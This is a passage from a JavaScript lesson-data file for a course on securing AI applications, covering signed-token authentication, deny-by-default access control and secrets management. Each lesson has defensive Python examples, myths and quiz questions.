    myths: [
      ['"Rate limiting is only about stopping attacks."', 'It also protects your budget and other users from one noisy client.'],
      ['"Comparing keys with == is fine."', 'Plain comparison can leak timing information; use a constant-time comparison.'],
    ],
    recap: ['Authenticate every request, compare keys in constant time.', 'Limit size and rate before calling the model.', 'Return safe, actionable errors.'],
    quiz: [
      Q('Which status code signals too many requests?', ['401', '413', '429', '500'], 2, '429 Too Many Requests tells the client to slow down.'),
      Q('Why check request size before calling the model?', ['Models cannot read large text', 'To avoid paying for and processing oversized inputs', 'To speed up TLS', 'It is required by JSON'], 1, 'Rejecting early saves cost and protects capacity.'),
    ],
    refs: ['owasp-api-top10', 'py-hmac', 'rfc6585', 'claude-rate-limits'],
  },
  {
    id: 'p11-1-authentication-and-authorization', minutes: 10, level: 'Intermediate',
    summary: 'Authentication proves who a caller is; authorization decides what they may do. Verify signed tokens on every request, check expiry, and then check permissions for the specific action, never trusting claims the client could edit.',
    keywords: ['authentication', 'authorization', 'signed token', 'jwt', 'oauth', 'permissions'],
    goals: ['Tell authentication from authorization', 'Verify a signed token and its expiry', 'See why unsigned claims cannot be trusted', 'Check permissions per action'],
    what: '**Authentication** (authn) answers "who are you?", usually with a password, single sign-on, or a **signed token** such as a JWT. **Authorization** (authz) answers "may you do this?" for each action, using roles or rules. A signed token contains **claims** (user id, role, expiry) plus a **signature** made with a server secret. The server verifies the signature and **expiry** on every request; if a client edits the role, the signature no longer matches. **OAuth 2.0** lets users grant an app limited access to another service without sharing passwords. In AI apps, the model never decides who is allowed to do what.',
    why: 'Many AI incidents come from tools or data being reachable by the wrong user, not from the model itself.',
    analogy: 'A hotel key card: the front desk checks your ID once and encodes the card (authentication); each door then decides whether that card opens it (authorization).',
    steps: [
      S('Two questions', 'AUTHN VS AUTHZ', 'First prove identity, then check permission for the specific action.', {
        ents: {
          a: card(-220, 0, 'authentication', ['who are you?', 'password, SSO, signed token'], { tone: 'blue' }),
          b: card(220, 0, 'authorization', ['may you do this?', 'roles, rules, ownership'], { tone: 'violet' }),
        },
      }, { hud: [['Order', 'authn, then authz']] }),
      S('Signed token', 'TOKEN', 'The token body holds user-17, role viewer and an expiry. The signature is an HMAC of the body with a server secret.', {
        ents: {
          a: null, b: null,
          k: toks(0, 0, [{ t: 'body: {sub: user-17, role: viewer, exp: 1000}', c: 'b' }, { t: '.', c: 's' }, { t: 'signature: HMAC(secret, body)', c: 'g' }], { title: 'token', maxW: 1 }),
        },
      }, { hud: [['Valid', 'until exp']] }),
      S('Tampering and expiry fail', 'VERIFY', 'Changing the role to admin breaks the signature. The original token is rejected after its expiry time.', {
        ents: {
          k: null,
          t: tbl(0, 0, ['token', 'check', 'result'], [['original, t=900', 'signature, expiry', 'accepted'], ['role edited to admin', 'signature', 'rejected'], ['original, t=1200', 'expiry', 'rejected']], { title: 'verification', hl: { r: 1 } }),
        },
      }, { hud: [['Trust', 'only verified claims']] }),
      S('Then authorize', 'AUTHZ', 'The verified role is viewer, which allows chat but not uploading documents or changing the prompt.', {
        ents: {
          t: null,
          t2: tbl(0, 0, ['role', 'chat', 'upload_docs', 'change_prompt'], [['viewer', 'yes', 'no', 'no'], ['admin', 'yes', 'yes', 'yes']], { title: 'permissions', hl: { r: 0 } }),
        },
      }, { hud: [['user-17 upload?', 'no']] }),
    ],
    examples: [
      'Using the company identity provider for SSO into an internal AI assistant.',
      'Passing the signed-in user\'s identity to tools so they apply that user\'s permissions.',
      'Short-lived tokens (minutes) for agent tool calls, refreshed by the backend.',
    ],
    code: { lang: 'python', title: 'verify a signed token, then check permission', src: `
# Authentication and authorization: verify a signed token (who you are), then check permissions (what you may do).
import hmac, hashlib, json, base64, time
SECRET = b"server-side-secret"            # example only; load from a secret store

def sign(claims):
    body = base64.urlsafe_b64encode(json.dumps(claims).encode())
    return body + b"." + hmac.new(SECRET, body, hashlib.sha256).hexdigest().encode()

def verify(token, now):
    body, sig = token.rsplit(b".", 1)
    if not hmac.compare_digest(sig, hmac.new(SECRET, body, hashlib.sha256).hexdigest().encode()):
        raise PermissionError("bad signature")
    claims = json.loads(base64.urlsafe_b64decode(body))
    if now > claims["exp"]: raise PermissionError("expired")
    return claims

PERMS = {"viewer": {"chat"}, "admin": {"chat", "upload_docs", "change_prompt"}}
tok = sign({"sub": "user-17", "role": "viewer", "exp": 1000})
c = verify(tok, now=900)
print("authenticated:", c["sub"], "| may upload_docs?", "upload_docs" in PERMS[c["role"]])
body, sig = tok.rsplit(b".", 1)                       # attacker edits the role but cannot re-sign
forged = json.loads(base64.urlsafe_b64decode(body)); forged["role"] = "admin"
tampered = base64.urlsafe_b64encode(json.dumps(forged).encode()) + b"." + sig
for t, now in [(tampered, 900), (tok, 1200)]:
    try: verify(t, now)
    except PermissionError as e: print("rejected:", e)`, caption: 'Output: authenticated user-17, may upload_docs False; the role-edited token rejected for bad signature; the old token rejected as expired. A minimal HMAC token for learning; use a maintained JWT or session library in production.' },
    details: [
      'Use established libraries and identity providers instead of writing your own token format.',
      'Keep tokens short-lived and support revocation for compromised sessions.',
      'For agents acting for users, pass the user\'s identity and scopes to tools rather than using a shared all-powerful key.',
    ],
    myths: [
      ['"Authentication is enough."', 'Knowing who someone is does not say what they may do; every action needs an authorization check.'],
      ['"Claims in a token can be trusted as sent."', 'Only claims whose signature you verified can be trusted.'],
    ],
    recap: ['Authn: who; authz: what.', 'Verify signature and expiry every time.', 'Check permissions per action, outside the model.'],
    quiz: [
      Q('A user edits the role in their token to admin. What should happen?', ['They become admin', 'Signature verification fails and the token is rejected', 'The model decides', 'Nothing changes'], 1, 'The signature covers the body, so any edit invalidates it.'),
      Q('Which question does authorization answer?', ['Who are you?', 'May you perform this action?', 'What is your password?', 'Which model to use?'], 1, 'Authorization decides permission for a specific action.'),
    ],
    refs: ['rfc7519', 'rfc6749', 'owasp-auth', 'owasp-authz-cheatsheet'],
  },
  {
    id: 'p11-1-access-control', minutes: 9, level: 'Intermediate',
    summary: 'Access control enforces who can do what to which resource. Deny by default, allow through explicit rules that consider role, action and ownership or tenant, and check on the server for every request.',
    keywords: ['access control', 'rbac', 'abac', 'deny by default', 'least privilege', 'tenant'],
    goals: ['Apply deny-by-default rules', 'Combine roles with ownership or tenant checks', 'Recognise broken access control', 'Apply least privilege to AI tools and data'],
    what: '**Access control** decides for each request whether a **subject** (user or service) may perform an **action** on a **resource**. **Deny by default**: if no rule allows it, refuse. **Role-based** access control (RBAC) grants permissions to roles; **attribute-based** access control (ABAC) also looks at attributes such as the resource\'s tenant or owner. Broken access control, such as reading another tenant\'s document by changing an id, is one of the most common web flaws. In AI apps, apply the same checks in retrieval and tool calls, and give the model only **least privilege**.',
    why: 'A model can be tricked into asking for anything. Access control in code is what stops it from getting data or actions the user is not entitled to.',
    analogy: 'An office building where your badge opens your floor only, and only during working hours, regardless of how politely you ask the door.',
    steps: [
      S('Subject, action, resource', 'MODEL', 'Every check takes these three things and returns allow or deny.', {
        ents: {
          u: usr(...xy(-280, 0), { label: 'alice (agent, acme)' }),
          p: shield(...xy(0, 0), { label: 'policy check', color: 'green' }),
          d: doc(...xy(280, 0), { label: 'policy.pdf (acme)', color: 'slab' }),
        },
        links: { up: ln('u', 'p', { label: 'read?' }), pd: ln('p', 'd', { label: 'allow' }) },
      }, { hud: [['Default', 'deny']], events: [pk('up', 'read', { c: 'request' })] }),
      S('Rules', 'RULES', 'Agents may read their own tenant\'s documents. Admins may also delete, but only within their own tenant.', {
        ents: {
          u: null, p: null, d: null,
          t: tbl(0, 0, ['role', 'action', 'condition'], [['agent', 'read', 'same tenant'], ['admin', 'read', 'same tenant'], ['admin', 'delete', 'same tenant']], { title: 'allow rules (everything else denied)' }),
        },
      }, { hud: [['Rules', '3']] }),
      S('Results', 'MATRIX', 'Alice can read but not delete. Bob is an admin, but of another tenant, so he gets nothing on acme documents.', {
        ents: {
          t: null,
          t2: tbl(0, 0, ['user', 'read acme doc', 'delete acme doc'], [['alice (agent, acme)', 'ALLOW', 'deny'], ['bob (admin, globex)', 'deny', 'deny']], { title: 'decisions', hl: { r: 1 } }),
        },
      }, { hud: [['Cross-tenant', 'denied']] }),
      S('Apply to AI paths', 'AI', 'The same checks must run when the model retrieves documents or calls tools on the user\'s behalf.', {
        ents: {
          t2: null,
          k: toks(0, 0, [{ t: 'retrieval filters by user access', c: 'b' }, { t: 'tools run with the user\'s permissions', c: 'o' }, { t: 'model never chooses permissions', c: 'g' }], { title: 'AI-specific', maxW: 1 }),
        },
      }, { hud: [['Principle', 'least privilege']] }),
    ],
    examples: [
      'Filtering vector search results by the user\'s groups before they reach the prompt.',
      'A tool that looks up orders only for the customer in the authenticated session.',
      'Separate read-only and write credentials for an agent\'s database tool.',
    ],
    code: { lang: 'python', title: 'deny-by-default role and tenant rules', src: `
# Access control: deny by default; allow only when a rule matches role, action and resource ownership.
RULES = [
    {"role": "agent",   "action": "read",   "own_tenant": True},
    {"role": "admin",   "action": "read",   "own_tenant": True},
    {"role": "admin",   "action": "delete", "own_tenant": True},
]
def allowed(user, action, resource):
    same = user["tenant"] == resource["tenant"]
    return any(r["role"] == user["role"] and r["action"] == action and (same or not r["own_tenant"]) for r in RULES)

alice = {"role": "agent", "tenant": "acme"}
bob = {"role": "admin", "tenant": "globex"}
doc = {"id": "policy.pdf", "tenant": "acme"}
for who, u in [("alice (agent, acme)", alice), ("bob (admin, globex)", bob)]:
    for act in ["read", "delete"]:
        print(f"{who:<20} {act:<6} acme doc -> {'ALLOW' if allowed(u, act, doc) else 'deny'}")`, caption: 'Output: alice read ALLOW, alice delete deny, bob read deny, bob delete deny. A minimal policy function for learning; larger systems use a policy engine or the database\'s own row-level security.' },
    details: [
      'Check access on the server for every request; hiding a button in the UI is not access control.',
      'Log denied requests; patterns of denials can reveal probing.',
      'Review permissions regularly and remove those no longer needed.',
    ],
    myths: [
      ['"If users cannot see a link, they cannot access the resource."', 'Attackers call APIs directly; the server must check every request.'],
      ['"Admins should be able to do everything everywhere."', 'Scope admin rights to what each admin needs, such as their own tenant.'],
    ],
    recap: ['Deny by default, allow by explicit rules.', 'Combine role with ownership or tenant.', 'Apply checks in retrieval and tool calls too.'],
    quiz: [
      Q('No rule matches a request. What should happen with deny-by-default?', ['Allow it', 'Deny it', 'Ask the model', 'Allow it for admins only'], 1, 'Deny-by-default refuses anything not explicitly allowed.'),
      Q('An admin from tenant B tries to delete tenant A\'s document. With tenant-scoped rules, the result is...', ['Allowed, admins can do anything', 'Denied, because the tenant does not match', 'Allowed if they ask nicely', 'Decided at random'], 1, 'The rule requires the same tenant, so cross-tenant actions are denied.'),
    ],
    refs: ['owasp-access-control', 'owasp-authz-cheatsheet', 'owasp-llm-top10', 'pg-rls'],
  },
  {
    id: 'p11-1-secrets-management', minutes: 9, level: 'Beginner',
    summary: 'Secrets such as API keys and database passwords belong in a secret store or environment, never in code, prompts or logs. Load them at startup, fail fast when one is missing, redact them from logs, and rotate them.',
    keywords: ['secrets management', 'api keys', 'environment variables', 'secret store', 'redaction', 'rotation'],
    goals: ['Keep secrets out of code, prompts and logs', 'Load secrets at startup and fail fast', 'Redact secrets in logs automatically', 'Plan for rotation and leaks'],
    what: 'A **secret** is any value that grants access: API keys, passwords, tokens, signing keys. Store secrets in a **secret manager** or inject them as **environment variables** at deploy time; never commit them to code or put them in **prompts**, where a model might repeat them. Load secrets at startup and **fail fast** if one is missing. Add a **logging filter** that masks secret patterns, because someone will eventually log one by mistake. **Rotate** secrets regularly and immediately after a suspected leak, and scan repositories for committed secrets.',
    why: 'Leaked AI provider keys are abused quickly, often to run up large bills. Secrets in prompts can be extracted by prompt injection.',
    analogy: 'Keeping house keys in a lockbox, not under the doormat, never writing the code on the door, and changing the locks if a key goes missing.',
    steps: [
      S('Where secrets must not be', 'NEVER', 'Code, prompts, logs and client apps are all places where secrets leak.', {
        ents: {
          k: toks(0, 0, [{ t: 'source code', c: 'r' }, { t: 'git history', c: 'r' }, { t: 'system prompts', c: 'r' }, { t: 'logs and traces', c: 'r' }, { t: 'browser or mobile app', c: 'r' }], { title: 'never store secrets in', maxW: 1 }),
        },
      }, { hud: [['Count', '5 places']] }),
      S('Inject at runtime', 'LOAD', 'The secret store injects values as environment variables. The app reads them at startup and stops if one is missing.', {
        ents: {
          k: null,
          s: lock(...xy(-240, 0), { label: 'secret store', color: 'green' }),
          a: srv(...xy(60, 0), { label: 'app startup', color: 'blue' }),
          m: cld(...xy(320, 0), { label: 'model API', color: 'slab' }),
        },
        links: { sa: ln('s', 'a', { label: 'env vars' }), am: ln('a', 'm', { label: 'key in header' }) },
      }, { hud: [['Missing secret', 'fail fast']], events: [pk('sa', 'MODEL_API_KEY', { c: 'message' })] }),
      S('Redact logs', 'REDACT', 'A developer logs a message containing the key. The logging filter replaces it before it is written.', {
        ents: {
          s: null, a: null, m: null,
          c: card(0, 0, 'log output', ['calling model with key sk-***', 'startup check: missing secret DB_PASSWORD'], { tone: 'green' }),
        },
      }, { hud: [['Leaked', 'nothing']] }),
      S('Rotate and respond', 'ROTATE', 'Rotate on a schedule and at once after a leak: create the new key, deploy it, revoke the old key, check usage logs.', {
        ents: {
          c: null,
          k2: toks(0, 0, [{ t: 'create new key', c: 'b' }, { t: 'deploy', c: 'o' }, { t: 'revoke old key', c: 'r' }, { t: 'review usage', c: 'g' }], { title: 'rotation' }),
        },
      }, { hud: [['After leak', 'rotate now']] }),
    ],
    examples: [
      'A pre-commit hook and CI scanner that block commits containing key patterns.',
      'A backend proxy so the mobile app never holds the model provider key.',
      'Separate keys per environment (dev, staging, production) with spending limits.',
    ],
    code: { lang: 'python', title: 'load from environment, fail fast, redact logs', src: `
# Secrets management: read secrets from the environment, fail fast if missing, and keep them out of logs.
import os, logging, re, io
os.environ["MODEL_API_KEY"] = "sk-demo-1234567890abcdef"      # set here only for the demo

def require(name):
    v = os.environ.get(name)
    if not v: raise RuntimeError(f"missing secret {name}")
    return v

class Redact(logging.Filter):
    PAT = re.compile(r"sk-[A-Za-z0-9-]{8,}")
    def filter(self, record):
        record.msg = self.PAT.sub("sk-***", str(record.msg)); return True

stream = io.StringIO()
log = logging.getLogger("app"); log.setLevel(logging.INFO)
h = logging.StreamHandler(stream); h.addFilter(Redact()); log.addHandler(h)
key = require("MODEL_API_KEY")
log.info(f"calling model with key {key}")                       # a mistake the filter catches
print("log line:", stream.getvalue().strip())
try: require("DB_PASSWORD")
except RuntimeError as e: print("startup check:", e)`, caption: 'Output: the log line shows sk-*** instead of the key, and startup reports the missing DB_PASSWORD. The key is a fake demo value; the pattern only matches this example format.' },
    details: [
      'Deleting a committed secret does not remove it from git history; treat it as leaked and rotate it.',
      'Use different keys per environment and per service, so a leak has limited reach.',
      'Many providers support spending limits and usage alerts; set them for every key.',
    ],
    myths: [
      ['"A private repository is a safe place for keys."', 'Private repos get cloned, forked and leaked; keep secrets out of all repos.'],
      ['"Putting the key in the system prompt is fine because users cannot see it."', 'Prompts can be extracted; the model does not need the key anyway.'],
    ],
    recap: ['Secrets live in a secret store, injected at runtime.', 'Fail fast and redact logs.', 'Rotate regularly and after any leak.'],
    quiz: [
      Q('A key was committed and then deleted in the next commit. What now?', ['Nothing, it is deleted', 'Treat it as leaked and rotate it', 'Make the repo private', 'Add it to the prompt instead'], 1, 'The key remains in history and may already be copied; rotate it.'),
      Q('Why should a mobile app not contain the model provider key?', ['Apps cannot do HTTPS', 'Anyone can extract it from the app', 'Keys are too long', 'Providers forbid apps'], 1, 'Client apps can be decompiled; keep keys on a server you control.'),
    ],
    refs: ['owasp-secrets', 'py-secrets', 'twelve-factor-config', 'owasp-logging-cheatsheet'],
  },
];
